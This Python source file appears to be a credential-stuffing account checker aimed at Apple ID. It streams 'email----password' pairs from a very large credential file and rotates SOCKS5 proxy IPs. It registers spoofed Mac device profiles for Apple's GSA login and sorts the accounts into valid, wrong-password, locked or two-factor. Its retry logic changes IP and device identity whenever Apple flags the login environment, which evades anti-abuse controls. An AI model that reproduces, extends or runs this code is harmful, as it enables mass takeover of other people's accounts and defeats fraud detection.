#!/usr/bin/env python3
"""极简线程模型：一个线程 = 一条 IP + 一台设备 + 一条长连接，跑完配额就退出。

共享 IP 池按低/高水位预热与补货；工作线程只从池中取还代理。
目的只有一个：量清楚"这套流程跑起来到底吃多少 CPU"。

每个线程做的事：
    1. 从按水位补货的共享 IP 池领取代理
    2. 建 SOCKS5 + TLS（requests.Session，keep-alive）
    3. 注册一台设备（fetch_headers registered=False，只做一次）
    4. 循环：取一个账号 → 向该设备领一个公共头(OTP) → 用同一条连接验证

用法：
    python3 simple.py --threads 50 --limit 200
    python3 simple.py --threads 50 --limit 200 --no-register   # 复用已注册设备
"""
from __future__ import annotations

import argparse
import collections
import heapq
import json
import os
import queue
import random
import re
import statistics
import sys
import threading
import time
import urllib.request

from successful_accounts import (SuccessfulAccountRegistry,
                                 compact_successful_accounts)
from platform_runtime import atomic_json_replace


SHUFFLE_SEED = 20261125
DELAYED_RETRY_SECONDS = 3.0
# The source is fully scanned and sparsely indexed before execution. Keep a
# large bounded sequential-read window so a 2GB source can feed workers at
# disk speed without duplicating the whole credential file in RAM.
# Per process, includes ready/retry/inflight until durable completion.
# No rate limiter: producer reads at available speed until either budget fills.
STREAM_READ_AHEAD_RECORDS = 10_000
STREAM_MAX_QUEUED_RECORDS = 10_000
STREAM_MAX_QUEUED_BYTES = 32 * 1024 * 1024
SEGMENT_SAMPLE_CAP = 4096  # 每进程、每指标；长任务保持定长诊断内存
DEBUG_FLAG = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), 'data', 'debug.enabled')
_DEBUG_CACHE = {'path': '', 'checked_at': 0.0, 'enabled': False}
_DEBUG_CACHE_LOCK = threading.Lock()

# Normal durable rows intentionally contain only the export identity,
# classification and one short reason. Rich rows remain in the bounded live
# in-memory dashboard; full durable detail is enabled only during diagnostics.
COMPACT_RESULT_KEYS = (
    'source_row_id', 'email', 'password', 'status',
)


def result_debug_enabled(path=None, now=None):
    """Check the shared on-demand flag at most once per second per process."""
    target = os.path.realpath(path or DEBUG_FLAG)
    clock = time.monotonic() if now is None else float(now)
    with _DEBUG_CACHE_LOCK:
        cached = _DEBUG_CACHE
        if cached['path'] == target and clock - cached['checked_at'] < 1.0:
            return bool(cached['enabled'])
        enabled = os.path.isfile(target)
        cached.update(path=target, checked_at=clock, enabled=enabled)
        return enabled


def request_device_metadata(identity):
    """Display the actual GSA Client-Info header, never the current OS default."""
    identity = identity if isinstance(identity, dict) else {}
    info = identity.get('X-MMe-Client-Info') or identity.get('X-Mme-Client-Info')
    if not isinstance(info, str):
        return {}
    match = re.match(r'^\s*<([^<>\r\n]{1,80})>\s*<([^<>\r\n]{1,120})>', info)
    if not match:
        return {}
    model, system = match.groups()
    parts = system.split(';')
    result = {}
    if re.fullmatch(r'[A-Za-z][A-Za-z0-9,._-]{0,63}', model):
        result['device_model'] = model
    if len(parts) >= 2 and re.fullmatch(r'\d{1,3}(?:\.\d{1,3}){0,3}', parts[1]):
        result['device_os_version'] = parts[1]
    return result


def result_stage(result):
    """Final GSA attempt only. Web retries never replace this stage."""
    value = str((result or {}).get('stage') or '').strip().casefold()
    return {'init': 'init', 'http_init': 'init',
            'complete': 'complete', 'http_complete': 'complete', 'comp': 'complete'}.get(value, '')


def compact_result_payload(row, debug=False):
    """Return account/password/status/reason, or full detail for diagnostics."""
    value = dict(row or {})
    if debug:
        return value
    compact = {key: value[key] for key in COMPACT_RESULT_KEYS
               if key in value and value[key] is not None}
    status = str(value.get('status') or value.get('final') or 'unknown')
    compact.setdefault('status', status)
    detail = str(value.get('detail') or '')
    apple_ec = value.get('ec')
    web_ec = value.get('web_ec')
    http = value.get('http')
    if apple_ec is not None:
        reason = f'apple_ec={apple_ec}'
    elif web_ec is not None:
        reason = f'web_ec={web_ec}'
    elif http is not None and str(http).strip() not in ('', '0', '200'):
        reason = f'http={http}'
    elif 'au=secondaryAuth' in detail:
        reason = 'au=secondaryAuth'
    elif 'au=repair' in detail:
        reason = 'au=repair'
    else:
        reason = f'status={status}'
    compact['detail'] = reason
    if value.get('gsa_au_state') in ('missing', 'null', 'non_string', 'blank', 'present', 'no_response'):
        compact['gsa_au_state'] = value['gsa_au_state']
        au = value.get('gsa_au')
        compact['gsa_au'] = au[:128] if isinstance(au, str) else None
    events = value.get('gsa_au_events')
    if isinstance(events, list):
        compact['gsa_au_events'] = [{key: event.get(key) for key in (
            'stage', 'state', 'au', 'ec', 'hsc', 'http', 'spd_present')}
            for event in events[-2:] if isinstance(event, dict)]
    attempt_details = value.get('attempt_details')
    if isinstance(attempt_details, list):
        allowed = ('attempt', 'stage', 'status', 'http', 'ec', 'hsc',
                   'au_state', 'au', 'retry_kind', 'retry_reason',
                   'timeout_like', 'elapsed_ms')
        bounded_details = [
            {key: item.get(key) for key in allowed if key in item}
            for item in attempt_details[-16:] if isinstance(item, dict)
        ]
        # A normal one-attempt result already persists its final AU events.
        # Keep the extra trace only when it explains retries/timeouts, avoiding
        # per-row storage growth on multi-gigabyte account files.
        if (len(bounded_details) > 1
                or any(item.get('timeout_like') for item in bounded_details)):
            compact['attempt_details'] = bounded_details
    retry_reason = value.get('retry_reason')
    if isinstance(retry_reason, str) and retry_reason:
        compact['retry_reason'] = retry_reason[:96]
    retry_ip_ms = value.get('retry_ip_ms')
    if isinstance(retry_ip_ms, list):
        compact['retry_ip_ms'] = [
            round(float(item), 1) for item in retry_ip_ms[-15:]
            if isinstance(item, (int, float))
        ]
    for key in ('proxy_changed', 'ip_wait_none'):
        if type(value.get(key)) is bool:
            compact[key] = value[key]
    try:
        proxy_change_count = int(value.get('proxy_change_count') or 0)
    except (TypeError, ValueError, OverflowError):
        proxy_change_count = 0
    if proxy_change_count > 0:
        compact['proxy_change_count'] = proxy_change_count
    for key in ('spd_ut', 'spd_authmode'):
        if type(value.get(key)) is int:
            compact[key] = value[key]
    for key in ('device_model', 'device_os_version'):
        item = value.get(key)
        if isinstance(item, str) and item and len(item) <= 64:
            compact[key] = item
    stage = result_stage(value)
    if stage:
        compact['stage'] = stage
    for key in ('attempts', 'web_attempts'):
        try:
            count = int(value.get(key) or 0)
        except (TypeError, ValueError, OverflowError):
            continue
        if count > (1 if key == 'attempts' else 0):
            compact[key] = count
    return compact


def compact_result_event(event, debug=None):
    """Persist rich rows only when the independent debug mode is enabled."""
    if event.get('_control'):
        return event
    enabled = result_debug_enabled() if debug is None else bool(debug)
    value = dict(event)
    live_row = dict(value.get('row') or {})
    durable = compact_result_payload(live_row, enabled)
    private = value.get('ledger_row')
    if isinstance(private, dict) and isinstance(private.get('result'), dict):
        private = dict(private)
        private['result'] = compact_result_payload(private['result'], enabled)
    elif isinstance(private, dict):
        private = compact_result_payload(private, enabled)
    value['row'] = live_row
    value['line'] = json.dumps(durable, ensure_ascii=False, separators=(',', ':'))
    value['ledger_row'] = private
    return value


class DelayedRetryQueue:
    """Bounded ready/retry/inflight scheduler fed by one producer.

    A retry moves an already-admitted record and therefore never opens a new
    source-admission slot.  Final records release their slot only after the
    result merger has flushed them to disk.
    """

    def __init__(self, rows, clock=time.monotonic, *, ready_max=8192,
                 max_records=16384, max_bytes=64 * 1024 * 1024,
                 record_size=None):
        self._normal = collections.deque()
        self._delayed = []
        self._sequence = 0
        self._ticket_sequence = 0
        self._clock = clock
        self._condition = threading.Condition()
        self._ready_max = max(1, int(ready_max))
        self._max_records = max(self._ready_max, int(max_records))
        self._max_bytes = max(1024, int(max_bytes))
        self._record_size = record_size or self._default_record_size
        self._admitted = 0
        self._admitted_bytes = 0
        self._inflight = {}
        self._thread_ticket = threading.local()
        self._completed = 0
        self._producer_done = False
        self._producer_error = None
        self._stopped = False
        self._paused = False
        self._producer = threading.Thread(
            target=self._produce, args=(iter(rows),),
            name='account-producer', daemon=True)
        self._producer.start()

    @staticmethod
    def _default_record_size(task):
        try:
            return max(1, sum(len(str(value).encode('utf-8'))
                              for value in task) + 32)
        except TypeError:
            return max(1, len(str(task).encode('utf-8')) + 32)

    def _produce(self, rows):
        try:
            for task in rows:
                size = self._record_size(task)
                if size > self._max_bytes:
                    raise ValueError('single task exceeds scheduler byte budget')
                with self._condition:
                    while (not self._stopped and
                           (len(self._normal) >= self._ready_max
                            or self._admitted >= self._max_records
                            or self._admitted_bytes + size > self._max_bytes)):
                        self._condition.wait(0.25)
                    if self._stopped:
                        break
                    self._ticket_sequence += 1
                    ticket = self._ticket_sequence
                    self._normal.append((ticket, task, size))
                    self._admitted += 1
                    self._admitted_bytes += size
                    self._condition.notify_all()
        except BaseException as exc:                              # noqa: BLE001
            with self._condition:
                self._producer_error = exc
                self._condition.notify_all()
        finally:
            with self._condition:
                self._producer_done = True
                self._condition.notify_all()

    def pending(self):
        with self._condition:
            # Keep the worker cohort alive while the bounded producer is
            # waiting for admission space, even if ready is momentarily empty.
            return self._admitted + (0 if self._producer_done or self._paused else 1)

    def delayed_count(self):
        with self._condition:
            return len(self._delayed)

    def ready_wait(self):
        """Return 0 for ready work, seconds until retry, or None if empty."""
        with self._condition:
            if self._paused:
                return 0.05 if self._inflight else None
            if self._delayed and self._delayed[0][0] <= self._clock():
                return 0.0
            if self._normal:
                return 0.0
            if self._delayed:
                return max(0.0, self._delayed[0][0] - self._clock())
            if not self._producer_done or self._inflight:
                return 0.05
            return None

    def take(self):
        with self._condition:
            if self._paused:
                return None, None, False
            if not self._normal and not self._delayed and not self._producer_done:
                self._condition.wait(0.1)
            now = self._clock()
            if self._delayed and self._delayed[0][0] <= now:
                _, _, ticket, task, context, size = heapq.heappop(self._delayed)
                self._inflight[ticket] = size
                self._thread_ticket.value = ticket
                return task, context, True
            if self._normal:
                ticket, task, size = self._normal.popleft()
                self._inflight[ticket] = size
                self._thread_ticket.value = ticket
                self._condition.notify_all()
                return task, None, False
            return None, None, False

    def defer(self, task, context, delay=DELAYED_RETRY_SECONDS):
        with self._condition:
            ticket = getattr(self._thread_ticket, 'value', None)
            if ticket not in self._inflight:
                raise RuntimeError('cannot defer a task that is not inflight')
            size = self._inflight.pop(ticket)
            self._thread_ticket.value = None
            if self._paused:
                # A paused retry is intentionally left non-terminal.  Resume
                # rereads it from the durable byte ledger instead of keeping
                # this process alive for another network attempt.
                self._admitted -= 1
                self._admitted_bytes -= size
                self._condition.notify_all()
                return 0
            self._sequence += 1
            heapq.heappush(
                self._delayed,
                (self._clock() + max(0.0, float(delay)), self._sequence,
                 ticket, task, context, size))
            self._condition.notify_all()
            return len(self._delayed)

    def terminal_ticket(self):
        """Return the current worker's admission ticket for durable release."""
        with self._condition:
            ticket = getattr(self._thread_ticket, 'value', None)
            if ticket not in self._inflight:
                raise RuntimeError('current thread has no inflight task')
            self._thread_ticket.value = None
            return ticket

    def complete_tickets(self, tickets):
        """Release exact persisted records and their byte budgets."""
        tickets = list(tickets)
        with self._condition:
            if len(set(tickets)) != len(tickets):
                raise RuntimeError('duplicate persisted scheduler ticket')
            missing = [ticket for ticket in tickets
                       if ticket not in self._inflight]
            if missing:
                raise RuntimeError('unknown persisted scheduler ticket')
            released_bytes = sum(self._inflight.pop(ticket)
                                 for ticket in tickets)
            self._admitted -= len(tickets)
            self._admitted_bytes -= released_bytes
            self._completed += len(tickets)
            self._condition.notify_all()

    def complete(self, count=1):
        """Release persisted terminal records back to the source producer."""
        count = max(0, int(count))
        with self._condition:
            if count > len(self._inflight):
                raise RuntimeError('persisted completion exceeds inflight tasks')
            tickets = list(self._inflight)[:count]
        self.complete_tickets(tickets)

    def finished(self):
        with self._condition:
            return ((self._paused or self._producer_done)
                    and self._producer_error is None
                    and self._admitted == 0)

    def producer_error(self):
        with self._condition:
            return self._producer_error

    def snapshot(self):
        with self._condition:
            return {
                'ready': len(self._normal), 'delayed': len(self._delayed),
                'inflight': len(self._inflight), 'admitted': self._admitted,
                'admitted_bytes': self._admitted_bytes,
                'completed': self._completed,
                'producer_done': self._producer_done,
                'producer_error': (type(self._producer_error).__name__
                                   if self._producer_error else ''),
                'stopped': self._stopped, 'paused': self._paused,
            }

    def request_pause(self):
        """Stop admission, drop queued work, and let inflight work finish.

        Dropped records have no terminal ledger row, so the existing resume
        path reads them again.  Only records already owned by workers remain.
        """
        with self._condition:
            if self._paused:
                return self._admitted
            self._paused = True
            self._stopped = True
            queued = list(self._normal)
            delayed = list(self._delayed)
            self._normal.clear()
            self._delayed.clear()
            released = len(queued) + len(delayed)
            released_bytes = sum(item[2] for item in queued)
            released_bytes += sum(item[5] for item in delayed)
            self._admitted -= released
            self._admitted_bytes -= released_bytes
            self._condition.notify_all()
            return self._admitted

    def stop(self):
        with self._condition:
            self._stopped = True
            self._condition.notify_all()


def ensure_open_file_limit(threads, resource_module=None):
    """Raise launchd's tiny descriptor limit before opening network sockets.

    macOS launchd jobs default to a soft RLIMIT_NOFILE of 256. A 1000-thread
    run reaches that ceiling during the first connection wave; getaddrinfo then
    surfaces the underlying EMFILE as a misleading NameResolutionError. Keep
    the hard limit unchanged and request enough descriptors for the workers.
    """
    if resource_module is None:
        try:
            import resource as resource_module
        except ImportError:
            return None
    soft, hard = resource_module.getrlimit(resource_module.RLIMIT_NOFILE)
    wanted = max(4096, max(1, int(threads)) * 8)
    infinity = getattr(resource_module, 'RLIM_INFINITY', -1)
    target = wanted if hard == infinity else min(wanted, hard)
    if soft < target:
        resource_module.setrlimit(resource_module.RLIMIT_NOFILE, (target, hard))
        soft = target
    return int(soft)


def anisette_concurrency_limit(threads, configured=0, proxied=False):
    """Keep full concurrency unless the operator explicitly sets a limit."""
    threads = max(1, int(threads))
    configured = int(configured or 0)
    if configured > 0:
        return min(threads, configured)
    return threads


def startup_worker_batches(total, batch_size=256, pilot_size=0):
    """Split thread creation into scheduler-friendly batches without gating.

    Every batch is started immediately.  ``pilot_size`` remains accepted for
    compatibility, but the normal path has no first-public-header barrier.
    """
    total = max(0, int(total))
    batch_size = max(1, int(batch_size))
    if not total:
        return []
    pilot_size = min(total, max(0, int(pilot_size or 0)))
    batches = [range(0, pilot_size)] if pilot_size else []
    batches.extend(range(start, min(total, start + batch_size))
                   for start in range(pilot_size, total, batch_size))
    return batches


def anisette_retry_delay(previous, jitter=None):
    """Stagger a direct provider retry so a transient outage cannot stampede."""
    if jitter is None:
        jitter = random.uniform(0.0, 0.5)
    return min(4.0, 2.0 ** max(0, int(previous))) + float(jitter)


def histogram_value_at(histogram, index):
    """Return the value at a zero-based rank in an integer-ms histogram."""
    total = sum(max(0, int(count)) for count in histogram.values())
    if total <= 0:
        return None
    index = max(0, min(int(index), total - 1))
    seen = 0
    for value, count in sorted((int(value), int(count))
                               for value, count in histogram.items()):
        seen += max(0, count)
        if index < seen:
            return value
    return None


def histogram_median(histogram):
    """Exact median without expanding all observations into a large list."""
    total = sum(max(0, int(count)) for count in histogram.values())
    if total <= 0:
        return None
    left = histogram_value_at(histogram, (total - 1) // 2)
    right = histogram_value_at(histogram, total // 2)
    return (left + right) / 2


def wait_for_proxy_when_tasks_remain(pending, stopped=False):
    """A temporary empty proxy pool must not retire a worker with queued work."""
    return int(pending) > 0 and not bool(stopped)


def wait_for_ready_device(pool, condition, stop, pending, timeout=0.5):
    """Lease only a fully registered device published by a producer.

    Business workers never reserve an unregistered slot.  Registration
    producers publish completed devices into ``pool`` and notify this
    condition; the timeout is only a lost-wakeup safeguard.
    """
    while not stop.is_set() and pending() > 0:
        lease = pool.acquire_ready_worker_slot()
        if lease is not None:
            return lease
        with condition:
            condition.wait(max(0.01, float(timeout)))
    return None


def _new_state_lock():
    """Return a queued mutex so the once-per-second live writer cannot starve.

    ``threading.Lock`` does not define which waiter is woken.  With hundreds of
    hot workers it can repeatedly favor a new result update over the live
    writer.  ``Semaphore(1)`` uses the condition wait queue while preserving the
    same context-manager API and mutual-exclusion semantics.
    """
    return threading.Semaphore(1)


def _shared_device_info(pool, profile, cache, gate, timeout, *, proxy=None,
                        provider_direct=False):
    """Return process-local client info without a file-lock stampede.

    The normal fixed device profile already contains both fields required by
    anisette, so it does not need ``DevicePool.info()`` at all.  In the
    ``--no-fix-os`` path, exactly one worker populates the process cache and the
    remaining workers reuse it instead of queueing on ``.info.lock``.
    """
    if profile:
        return {'client_info': profile['client_info'],
                'user_agent': profile['user_agent']}
    with gate:
        if cache:
            return dict(cache)
        value = pool.info(timeout, proxy=proxy, provider_direct=provider_direct)
        cache.update(value)
        return dict(value)


def _proxy_host(proxy):
    """Return a credential-free endpoint label while preserving its port.

    Supplier gateway hosts expose independent proxy exits on different ports,
    so hiding the port made unrelated endpoints look identical in diagnostics.
    """
    if not proxy:
        return ''
    try:
        parsed = urllib.parse.urlsplit(str(proxy))
        host = parsed.hostname or ''
        if ':' in host and not host.startswith('['):
            host = f'[{host}]'
        return f'{host}:{parsed.port}' if parsed.port is not None else host
    except (TypeError, ValueError):
        return str(proxy).split('@')[-1]


def proxy_entry_metrics(entries):
    """Summarize successful proxy entry acquisitions without credentials."""
    labels = [str(entry).strip() for entry in (entries or [])
              if str(entry).strip()]
    changes = sum(1 for previous, current in zip(labels, labels[1:])
                  if previous != current)
    return labels, bool(changes), changes


def load_accounts(path, limit, shuffle=True):
    rows = [l.strip() for l in open(path, encoding='utf-8', errors='replace')
            if l.strip() and '----' in l]
    if shuffle:
        # 固定种子：多进程各自按 offset 切片时必须看到完全相同的顺序，
        # 否则切片互相重叠，会重复验证同一批账号、漏掉另一批。
        import random
        random.Random(SHUFFLE_SEED).shuffle(rows)
    if limit:
        rows = rows[:limit]
    out = []
    for line in rows:
        email, _, password = line.partition('----')
        out.append((email.strip(), password.strip()))
    return out


def open_account_rows(path, source_index='', offset=0, limit=0):
    """Open either the indexed streaming range or the legacy loaded source."""
    offset = max(0, int(offset or 0))
    limit = max(0, int(limit or 0))
    if source_index:
        from gsanode import IndexedLocalFileSource, PreparationService
        prepared = PreparationService.load_index(source_index, path)
        reader = IndexedLocalFileSource(prepared)
        available = max(0, reader.total - offset)
        count = available if not limit else min(limit, available)
        rows = ((record.row_id, record.account, record.password)
                for record in reader.iter_range(offset, count))
        return rows, count, reader, 'indexed_range'
    if offset or limit:
        full = load_accounts(path, 0)
        legacy_rows = full[offset:offset + limit] if limit else full[offset:]
    else:
        legacy_rows = load_accounts(path, 0)
    rows = ((offset + index, account, password)
            for index, (account, password) in enumerate(legacy_rows))
    return rows, len(legacy_rows), None, 'legacy_loaded'


def open_byte_account_rows(path, plan_path, shard_id, out_path, task_id='',
                           limit=0, max_line_bytes=64 * 1024):
    """Open one immutable byte shard without counting or indexing the source.

    Every physical line is admitted so the byte ledger can advance one
    continuous durable prefix.  Only ``valid`` records reach Apple; empty,
    invalid and oversized records are committed as bounded skip facts.
    """
    from gsanode import (ByteRangeAccountSource, ByteResultLedger,
                         ByteShardPlan, LineKind, align_line_start)
    plan = ByteShardPlan.load(plan_path)
    plan.source.verify()
    shard_id = int(shard_id)
    try:
        shard = next(item for item in plan.shards if item.shard_id == shard_id)
    except StopIteration as exc:
        raise ValueError(f'byte shard {shard_id} is not in the fixed plan') from exc
    if os.path.realpath(path) != os.path.realpath(plan.source.path):
        raise ValueError('byte plan source differs from --accounts')
    with open(path, 'rb') as handle:
        aligned_start = align_line_start(
            handle, shard.range_start, plan.source.size)
    route = 'prefix' if int(limit or 0) else 'full'
    manifest = {
        'task_id': str(task_id or os.path.basename(out_path)),
        'source_generation_id': plan.source.generation_id,
        'fixed_plan_id': plan.fixed_plan_id,
        'logical_shard_id': shard.shard_id,
        'range_start': shard.range_start,
        'range_end': shard.range_end,
        'aligned_start': aligned_start,
        'route': route,
        'limit': int(limit or 0),
        'durability': 'process',
        'parser_version': plan.parser_version,
        'boundary_rule_version': plan.boundary_rule_version,
        'max_line_bytes': int(max_line_bytes),
        'result_schema': 1,
    }
    out_path = str(out_path)
    ledger = ByteResultLedger(
        out_path + '.byte-ledger.sqlite3', jsonl_path=out_path,
        manifest=manifest)
    checkpoint = ledger.checkpoint()
    has_existing_terminals = bool(
        int(checkpoint.get('durable_valid_terminal') or 0)
        or int(checkpoint.get('durable_skipped_terminal') or 0))
    state = {
        'discovered_valid': int(checkpoint['retired_prefix_valid']),
        'discovered_physical': int(checkpoint['retired_prefix_physical']),
        'reader_exhausted': False,
        'stop_reason': None,
        'actual_next_line_offset': int(checkpoint['next_safe_offset']),
        'actual_io_bytes': 0,
        'source_size': plan.source.size,
        'range_start': shard.range_start,
        'range_end': shard.range_end,
        'aligned_start': aligned_start,
    }

    def rows():
        source = ByteRangeAccountSource(
            path, int(checkpoint['next_safe_offset']), shard.range_end,
            max_line_bytes=max_line_bytes, expected_identity=plan.source)
        selected = int(checkpoint['retired_prefix_valid'])
        try:
            for line in source.iter_lines():
                existing = (has_existing_terminals and
                            ledger.has_terminal(line.line_start_offset))
                if line.kind is LineKind.VALID:
                    selected += 1
                    state['discovered_valid'] = selected
                state['discovered_physical'] += 1
                state['actual_next_line_offset'] = line.next_line_start
                meta = {
                    'line_start_offset': line.line_start_offset,
                    'next_line_start': line.next_line_start,
                    'kind': line.kind.value,
                    'content_bytes': line.content_bytes,
                    'preview': line.preview,
                    'detail': line.detail,
                    'existing': existing,
                }
                yield (line.line_start_offset, line.account, line.password, meta)
                if route == 'prefix' and selected >= int(limit):
                    state['reader_exhausted'] = True
                    state['stop_reason'] = 'limit_reached'
                    return
            state['reader_exhausted'] = True
            state['stop_reason'] = source.stop_reason or 'file_eof'
            state['actual_next_line_offset'] = max(
                state['actual_next_line_offset'], source.aligned_start)
        finally:
            state['actual_io_bytes'] = source.actual_io_bytes

    return rows(), ledger, checkpoint, state, shard.threads


def proxy_alive(proxy, timeout=8.0):
    """探活：经 SOCKS5 打一次 GET，**必须用系统 CA 正常校验**。

    关掉校验只能掩盖 TLS 链路本身的问题，会把"证书都不对"的出口当成好出口。
    """
    import requests
    session = requests.Session()
    session.trust_env = False
    try:
        session.get('https://gsa.apple.com/',
                    proxies={'http': proxy, 'https': proxy},
                    timeout=(timeout, timeout), verify=True, allow_redirects=False)
        return True
    except Exception:                                              # noqa: BLE001
        return False
    finally:
        session.close()


def web_auth_type(web, trace=None):
    """取 Web 完成阶段的 authType。

    idmsa 的安全结果不带 auth_type，该字段只在 trace.complete
    里返回；兼容测试或旧实现直接放在结果中的情况。
    """
    web = web if isinstance(web, dict) else {}
    trace = trace if isinstance(trace, dict) else {}
    complete = trace.get('complete') if isinstance(trace.get('complete'), dict) else {}
    return str(complete.get('auth_type') or web.get('auth_type') or '').strip().casefold()


def classify_web_method(web, trace=None):
    """把 au=repair 的 web 响应细化成具体流程。

    对应 cluster-lab 的 _repair_probe_method：
      verification_code  — 确实是验证码挑战
      security_repair    — 安全修复流程，不是验证码
      repair_unspecified — 还是说不清
    """
    web = web if isinstance(web, dict) else {}
    status = str(web.get('status') or '').strip().casefold()
    auth = web_auth_type(web, trace)
    if status == 'need_2fa' and auth in ('hsa', 'hsa2'):
        return 'verification_code'
    if auth in ('sa', 'non-sa', 'dnu') or status == 'needs_setup':
        return 'security_repair'
    return 'repair_unspecified'


def needs_secondary_web_verification(status, auth_type, verify_repair=False,
                                     web_resume=False, *, spd_decided=False, debug_verify=False):
    """Default to GSA/SPD; checkbox enables secondaryAuth/repair Web review."""
    auth = str(auth_type or '').strip().casefold()
    return bool(web_resume or (debug_verify and status in ('valid', 'need_2fa')) or (
        bool(verify_repair) and status in ('valid', 'need_2fa')
        and auth in ('secondaryauth', 'repair')))


def refine_repair_web_status(gsa_status, web, trace=None, *,
                             required=False, web_status=None):
    """Web明确证明密码才算正确；强制核验时采用Web的明确结论。"""
    web = web if isinstance(web, dict) else {}
    auth = web_auth_type(web, trace)
    status = str(web.get('status') or '').strip().casefold()
    if auth in ('sa', 'non-sa') and status in ('valid', 'needs_setup'):
        return 'valid'
    if not required:
        return gsa_status
    verdict = str(web_status or status or 'error').strip().casefold()
    if verdict in ('wrong_password', 'security_lock', 'locked',
                   'not_active', 'not_found', 'need_2fa'):
        return verdict
    if verdict in ('web_timeout', 'web_unavailable', 'timeout'):
        return 'timeout'
    return 'error'


# 只有这些原因值得换环境重试；明确结论（密码错/锁定/不存在/双重验证）绝不重试
RETRY_HTTP0 = 'http0'        # 连不上 → 换 IP
RETRY_5XX = '5xx'            # 502/503/504 → 换 IP
RETRY_ENV = 'env'            # -22421 设备环境异常 → 换 IP + 换公共头
RETRY_DEVICE = 'device'      # 明确设备环境拒绝 → 删设备 + 换 IP + 重新注册
RETRY_TIMEOUT = 'timeout'    # 超时 → 换 IP
RETRY_NONE = None

DEVICE_ENVIRONMENT_REASON = (
    'this action could not be completed due to possible environment'
)


# Apple 对部分账号要求"必须用真 Mac 登录"，GSA 通道满足不了，不重试也不改判
EC_NEED_MAC = -23782
EC_COMPLETE_SUSPICIOUS = -20970

# macOS Sonoma candidate profile. Only newly allocated identities use this profile.
# Keep version/build/UA/model together; never rewrite a provisioned old identity.
_OS = 'Mac OS X;10.13.6;17G65'
_UA = 'akd/1.0 CFNetwork/902.2 Darwin/17.7.0'
_KIT = '<com.apple.AuthKit/1 (com.apple.akd/1.0)>'
DEVICE_MODELS = ('MacBookPro11,1', 'MacBookPro12,1', 'MacBookAir6,2', 'MacBookAir7,2')


def device_profile(pool, slot):
    """Template pool assigns once; registered identity pool reuses its pinned profile."""
    from fastcheck.device_profiles import assign_device_profile
    return assign_device_profile(pool, slot)


def suspicious_complete_result(result):
    """Return true only for the ambiguous post-init -20970 response.

    Reaching complete proves that init supplied an SRP challenge, but a
    complete error without a verified M2 does not prove that the password was
    accepted.  Apple has returned a later correct/wrong-password verdict for
    some of these rows, so they must rotate IP and remain separate from a
    confirmed init/iForgotAppleIdLocked lock.
    """
    if result_stage(result) != 'complete':
        return False
    if result.get('password_verified') is True:
        return False
    try:
        return int(result.get('apple_ec')) == EC_COMPLETE_SUSPICIOUS
    except (TypeError, ValueError):
        return False


def attempt_debug_record(result, attempt, retry_type=None, retry_reason='',
                         elapsed_ms=None):
    """Return one bounded, credential-free GSA attempt summary for the UI."""
    result = result if isinstance(result, dict) else {}
    stage = result_stage(result) or str(result.get('stage') or '')[:24]
    events = result.get('gsa_au_events')
    events = events if isinstance(events, list) else []
    event = next((item for item in reversed(events)
                  if isinstance(item, dict) and item.get('stage') == stage), None)
    if event is None:
        event = next((item for item in reversed(events)
                      if isinstance(item, dict)), {})

    def integer(value):
        try:
            return int(value) if value is not None else None
        except (TypeError, ValueError, OverflowError):
            return None

    http = integer(result.get('http'))
    if http is None:
        http = integer(event.get('http'))
    ec = integer(result.get('apple_ec'))
    if ec is None:
        ec = integer(event.get('ec'))
    hsc = integer(event.get('hsc'))
    au_state = str(event.get('state') or result.get('gsa_au_state') or '')[:24]
    au = event.get('au') if isinstance(event.get('au'), str) else result.get('gsa_au')
    au = au[:128] if isinstance(au, str) else None
    status = str(result.get('status') or '')[:32]
    retry_name = str(retry_type or '')[:32]
    reason = str(retry_reason or result.get('kind') or status)[:96]
    timeout_like = bool(
        retry_name in (RETRY_HTTP0, RETRY_5XX, RETRY_TIMEOUT)
        or status == 'timeout' or http == 0 or http in (500, 502, 503, 504))
    item = {
        'attempt': max(1, int(attempt or 1)), 'stage': stage,
        'status': status, 'http': http, 'ec': ec, 'hsc': hsc,
        'au_state': au_state, 'au': au, 'retry_kind': retry_name,
        'retry_reason': reason, 'timeout_like': timeout_like,
    }
    if isinstance(elapsed_ms, (int, float)):
        item['elapsed_ms'] = round(float(elapsed_ms), 1)
    return item


def refine_status(result, bucket):
    """在 result_bucket 之上补一个明确的分类：-23782 = 需要真机。"""
    from fastcheck.status import verified_spd_bucket, explicit_au_bucket
    spd_bucket = verified_spd_bucket(result)
    if spd_bucket is not None:
        return spd_bucket
    if (bucket == 'suspicious'
            or result.get('retry_exhausted') == 'complete_ec_-20970'):
        return 'suspicious'
    au_bucket = explicit_au_bucket(result)
    if au_bucket is not None:
        return au_bucket
    try:
        ec = int(result.get('apple_ec'))
    except (TypeError, ValueError):
        return bucket
    if ec == EC_NEED_MAC:
        return 'need_mac'
    return bucket


def retry_kind(result, bucket):
    """判断这次结果要不要重试，以及该换什么。

    返回 (kind, summary)：
      RETRY_HTTP0 / RETRY_5XX / RETRY_TIMEOUT → 换 IP 再来
      RETRY_ENV                               → 换 IP 且换公共头
      RETRY_DEVICE                            → 删除当前设备并重新注册
      RETRY_NONE                              → 结果明确，不重试
    """
    # complete/-20970 is not treated like init/iForgotAppleIdLocked.  It has
    # already passed init, has no verified M2, and is allowed the same IP
    # rotation budget as a timeout before becoming a suspicious final result.
    if (bucket not in ('valid', 'need_2fa')
            and suspicious_complete_result(result)):
        return RETRY_TIMEOUT, 'complete_ec=-20970'
    if bucket in ('wrong_password', 'locked', 'security_lock', 'not_active',
                  'not_found', 'valid', 'need_2fa', 'need_mac'):
        return RETRY_NONE, ''                    # 明确结论，重试没意义
    try:
        http = int(result.get('http') or 0)
    except (TypeError, ValueError):
        http = 0
    try:
        ec = int(result.get('apple_ec'))
    except (TypeError, ValueError):
        ec = None
    reason_values = (result.get('apple_message'), result.get('reason'),
                     result.get('detail'))
    normalized_reasons = (' '.join(str(value).split()).casefold()
                          for value in reason_values if value)
    if any(DEVICE_ENVIRONMENT_REASON in value
           for value in normalized_reasons):
        return RETRY_DEVICE, 'device_environment'
    if ec == -22421:
        return RETRY_ENV, f'ec={ec}'
    if http == 0:
        return RETRY_HTTP0, 'http=0'
    if http in (500, 502, 503, 504):
        return RETRY_5XX, f'http={http}'
    if bucket == 'timeout':
        return RETRY_TIMEOUT, f'http={http}'
    return RETRY_NONE, ''


def finalize_retry_exhausted(result):
    """Convert exhausted ambiguous responses into durable final categories."""
    if suspicious_complete_result(result):
        result['suspicious_original_status'] = str(result.get('status') or '')
        result['retry_exhausted'] = 'complete_ec_-20970'
        result['status'] = 'suspicious'
        return result
